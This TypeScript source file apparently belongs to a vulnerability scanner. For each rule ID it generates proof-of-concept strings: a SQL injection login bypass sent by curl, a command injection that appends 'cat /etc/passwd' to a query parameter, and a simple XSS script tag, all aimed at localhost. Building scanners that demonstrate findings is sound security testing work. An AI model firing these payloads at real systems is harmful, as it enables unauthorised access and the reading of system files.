import { Finding } from "@vulnguard/shared/types"
export function generatePoC(finding: Finding): string | null {
  switch (finding.ruleId) {

    // SQL Injection
    case "VG-001":
      return `
curl -X POST http://localhost:3000/rest/user/login \\
  -H "Content-Type: application/json" \\
  -d '{"email":"admin' OR 1=1--","password":"x"}'
`

    // Command Injection
    case "VG-002":
      return `
curl "http://localhost:3000/?cmd=ls;cat /etc/passwd"
`

    // XSS
    case "VG-003":
      return `
<script>alert('XSS')</script>
`

    default:
      return null
  }
}